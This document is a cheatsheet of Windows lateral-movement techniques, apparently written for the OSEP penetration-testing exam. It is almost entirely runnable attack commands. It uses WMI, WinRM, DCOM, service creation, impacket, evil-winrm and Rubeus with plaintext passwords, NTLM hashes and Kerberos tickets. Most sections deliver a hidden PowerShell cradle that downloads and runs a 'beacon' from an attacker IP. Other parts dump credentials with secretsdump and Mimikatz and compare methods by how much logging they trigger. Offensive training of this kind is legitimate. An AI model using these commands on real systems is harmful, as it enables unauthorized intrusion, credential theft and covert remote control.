# Lateral Movement Cheatsheet — OSEP Exam Ready

## Decision Tree: Which Method to Use

```
Do you have PLAINTEXT password?
├── YES → WinRM available (5985)?
│   ├── YES → WinRM (best — interactive, captures output)
│   └── NO  → WMI (445 open? very reliable, no output)
│             → SMB/SCM service (445 open? runs as SYSTEM)
│
├── NTLM HASH only (no plaintext)?
│   ├── From Kali → impacket wmiexec/psexec/smbexec (BEST)
│   └── From Windows → OverPass-the-Hash (Rubeus → Kerberos ticket)
│
└── KERBEROS TICKET?
    └── Pass-the-Ticket → Inject ticket → access resources
```

**Port Requirements:**

| Method | Port | Protocol |
|--------|------|----------|
| WMI | 135 + dynamic | RPC/DCOM |
| WinRM | 5985 (HTTP) / 5986 (HTTPS) | HTTP |
| SMB/SCM | 445 | SMB |
| DCOM | 135 + dynamic | RPC/DCOM |
| PSExec | 445 + 135 | SMB + RPC |
| RDP | 3389 | RDP |

---

## 1. WMI Execution (Port 135 + 445)

### From PowerShell (with plaintext creds)

```powershell
# ── Single command (no output) ──
$user = "CORP\admin"; $pass = "P@ssword123"
$sec = ConvertTo-SecureString $pass -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential($user, $sec)

# Run command on remote host
Invoke-WmiMethod -ComputerName 172.16.130.5 -Credential $cred `
    -Class Win32_Process -Name Create -ArgumentList "cmd /c whoami > C:\Windows\Tasks\out.txt"

# ── Using our ps_psexec.ps1 (loads all methods) ──
. .\ps_psexec.ps1
Invoke-CustomPSExec -Target 172.16.130.5 -Command "whoami" `
    -User "CORP\admin" -Pass "P@ssword123" -Method WMI

# ── Send Adaptix beacon to target ──
Invoke-PSExecCradle -Target 172.16.130.5 -User "CORP\admin" `
    -Pass "P@ssword123" -LHOST 192.168.45.175
```

### From Kali (with hash — PTH)

```bash
# wmiexec — semi-interactive shell
impacket-wmiexec -hashes :NTLMHASH CORP/admin@172.16.130.5

# wmiexec — single command
impacket-wmiexec -hashes :NTLMHASH CORP/admin@172.16.130.5 'whoami'

# wmiexec — send beacon cradle
impacket-wmiexec -hashes :NTLMHASH CORP/admin@172.16.130.5 \
    'powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\"http://192.168.45.175/ps_runner_cradle.ps1\")"'
```

---

## 2. WinRM / PS Remoting (Port 5985)

### From PowerShell

```powershell
$user = "CORP\admin"; $pass = "P@ssword123"
$sec = ConvertTo-SecureString $pass -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential($user, $sec)

# ── Single command (captures output!) ──
Invoke-Command -ComputerName 172.16.130.5 -Credential $cred `
    -ScriptBlock { whoami; hostname; ipconfig }

# ── Interactive session ──
Enter-PSSession -ComputerName 172.16.130.5 -Credential $cred

# ── Run script from file ──
Invoke-Command -ComputerName 172.16.130.5 -Credential $cred `
    -FilePath .\ps_mimikatz_sam.ps1

# ── Send beacon cradle ──
Invoke-Command -ComputerName 172.16.130.5 -Credential $cred `
    -ScriptBlock { IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1') }

# ── Multiple targets at once ──
$targets = @("172.16.130.5", "172.16.130.6", "172.16.130.10")
Invoke-Command -ComputerName $targets -Credential $cred `
    -ScriptBlock { whoami; hostname }
```

### From Kali

```bash
# evil-winrm — interactive PS session with PTH
evil-winrm -i 172.16.130.5 -u admin -H NTLMHASH

# evil-winrm — with password
evil-winrm -i 172.16.130.5 -u admin -p 'P@ssword123'

# evil-winrm — upload/download files
*Evil-WinRM* PS> upload /home/kali/beacon.exe C:\Windows\Tasks\beacon.exe
*Evil-WinRM* PS> download C:\Windows\Tasks\sam.hive /home/kali/sam.hive
```

---

## 3. DCOM Execution (Port 135)

DCOM (Distributed Component Object Model) lets you instantiate COM objects on remote machines. Several COM objects have methods that execute commands.

### Method A: MMC20.Application (Most Common)

```powershell
$target = "172.16.130.5"

# Create remote MMC instance
$com = [activator]::CreateInstance(
    [type]::GetTypeFromProgID("MMC20.Application", $target)
)

# ExecuteShellCommand runs a command on the remote host
# Parameters: Command, Directory, Parameters, WindowState
$com.Document.ActiveView.ExecuteShellCommand(
    "powershell",      # command
    $null,             # directory
    "-ep bypass -w hidden -c `"IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')`"",  # args
    "7"                # minimized
)
```

### Method B: ShellWindows

```powershell
$target = "172.16.130.5"

$com = [activator]::CreateInstance(
    [type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39", $target)
)

# Get the first shell window item
$item = $com.Item()

# Execute command through Explorer's shell
$item.Document.Application.ShellExecute(
    "powershell.exe",
    "-ep bypass -w hidden -c `"IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')`"",
    "C:\Windows\System32",
    $null,
    0  # hidden
)
```

### Method C: ShellBrowserWindow

```powershell
$target = "172.16.130.5"

$com = [activator]::CreateInstance(
    [type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880", $target)
)

$com.Document.Application.ShellExecute(
    "powershell.exe",
    "-ep bypass -w hidden -c `"IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')`"",
    "C:\Windows\System32",
    $null,
    0
)
```

### DCOM Notes

- Requires admin on target + DCOM enabled (default in domain environments)
- Firewall must allow RPC (135 + dynamic ports)
- Parent process is `svchost.exe` or `mmc.exe` — less suspicious than PSExec
- No output returned — use file redirect or beacon callback

---

## 4. SMB / Service Execution (Port 445)

### SCM Service Method (from PowerShell — our ps_psexec.ps1)

```powershell
. .\ps_psexec.ps1

# Create + start + delete a service (runs as SYSTEM)
Invoke-CustomPSExec -Target 172.16.130.5 -Method SCM `
    -Command "cmd /c powershell -ep bypass -w hidden -c `"IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')`"" `
    -User "CORP\admin" -Pass "P@ssword123"
```

### From Kali (impacket)

```bash
# psexec — uploads exe, creates service, runs as SYSTEM
impacket-psexec CORP/admin:'P@ssword123'@172.16.130.5
impacket-psexec -hashes :NTLMHASH CORP/admin@172.16.130.5

# smbexec — no file upload (stealthier), uses cmd.exe service
impacket-smbexec CORP/admin:'P@ssword123'@172.16.130.5
impacket-smbexec -hashes :NTLMHASH CORP/admin@172.16.130.5

# atexec — uses Task Scheduler, single command
impacket-atexec CORP/admin:'P@ssword123'@172.16.130.5 'whoami'
```

### sc.exe Remote Service (manual)

```cmd
:: Create service on remote host
sc \\172.16.130.5 create EvilSvc binpath= "cmd /c powershell -ep bypass -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')\"" start= demand
sc \\172.16.130.5 start EvilSvc
sc \\172.16.130.5 delete EvilSvc
```

---

## 5. Pass-the-Hash (PTH)

### From Kali (NTLM hash, no plaintext needed)

```bash
# Hash format: LMHash:NTLMHash
# If you only have NTLM: aad3b435b51404eeaad3b435b51404ee:NTLMHASH

# Interactive shells
impacket-wmiexec -hashes :NTLMHASH CORP/admin@172.16.130.5
impacket-psexec  -hashes :NTLMHASH CORP/admin@172.16.130.5
impacket-smbexec -hashes :NTLMHASH CORP/admin@172.16.130.5
evil-winrm -i 172.16.130.5 -u admin -H NTLMHASH

# Dump more creds from remote host
impacket-secretsdump -hashes :NTLMHASH CORP/admin@172.16.130.5

# Send beacon
impacket-wmiexec -hashes :NTLMHASH CORP/admin@172.16.130.5 \
    'powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\"http://192.168.45.175/ps_runner_cradle.ps1\")"'
```

### From Windows (OverPass-the-Hash: NTLM → Kerberos)

```powershell
# Rubeus — request TGT with NTLM hash, inject into current session
.\Rubeus.exe asktgt /user:admin /domain:corp.local /rc4:NTLMHASH /ptt

# Verify ticket was injected
klist

# Now use Kerberos auth (no password needed)
dir \\DC01\C$
Enter-PSSession -ComputerName DC01
Invoke-Command -ComputerName DC01 -ScriptBlock { whoami }
```

---

## 6. Pass-the-Ticket (PTT)

### Extract Tickets

```powershell
# Rubeus — dump all tickets from current session
.\Rubeus.exe triage
.\Rubeus.exe dump

# Rubeus — dump specific user's TGT
.\Rubeus.exe dump /user:admin /service:krbtgt

# Mimikatz — export all tickets to .kirbi files
sekurlsa::tickets /export
```

### Inject Tickets

```powershell
# Rubeus — inject a .kirbi ticket
.\Rubeus.exe ptt /ticket:ticket.kirbi

# Rubeus — inject base64 ticket (from dump output)
.\Rubeus.exe ptt /ticket:doIFqjCCBaa...base64...

# Mimikatz
kerberos::ptt ticket.kirbi

# Verify
klist
```

### From Kali (impacket with .ccache tickets)

```bash
# Convert .kirbi to .ccache
impacket-ticketConverter ticket.kirbi ticket.ccache

# Use ticket
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass corp.local/admin@DC01.corp.local
impacket-wmiexec -k -no-pass corp.local/admin@DC01.corp.local
impacket-secretsdump -k -no-pass corp.local/admin@DC01.corp.local
```

---

## 7. Beacon Delivery Quick Reference

Every lateral movement method above can deliver our Adaptix beacon. The pattern is always the same — execute a PowerShell download cradle on the target:

```
powershell -ep bypass -w hidden -nop -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')"
```

| Method | How to Deliver Cradle |
|--------|-----------------------|
| WMI | `Invoke-WmiMethod ... -ArgumentList "powershell -ep bypass ..."` |
| WinRM | `Invoke-Command ... -ScriptBlock { IEX(...) }` |
| DCOM | `$com.Document.ActiveView.ExecuteShellCommand("powershell", ...)` |
| SMB/SCM | `sc \\target create ... binpath= "powershell ..."` |
| Impacket | `impacket-wmiexec ... 'powershell -ep bypass ...'` |
| evil-winrm | Execute cradle in the interactive shell |

**Remember:** If target has CLM, deliver `clm_bypass_msbuild.csproj` first, which runs the cradle inside a FullLanguage runspace.

---

## Stealth Comparison

| Method | Noise Level | Parent Process | Logs Generated |
|--------|-------------|---------------|----------------|
| WinRM | Low | `wsmprovhost.exe` | PowerShell + WinRM logs |
| WMI | Low | `WmiPrvSE.exe` | WMI event logs |
| DCOM | Low | `svchost.exe` / `mmc.exe` | DCOM event logs |
| SMB/SCM (psexec) | **High** | `services.exe` | Service creation + SMB logs |
| smbexec | Medium | `cmd.exe` via service | Service logs |
| RDP | **High** | `explorer.exe` | RDP + logon event logs |
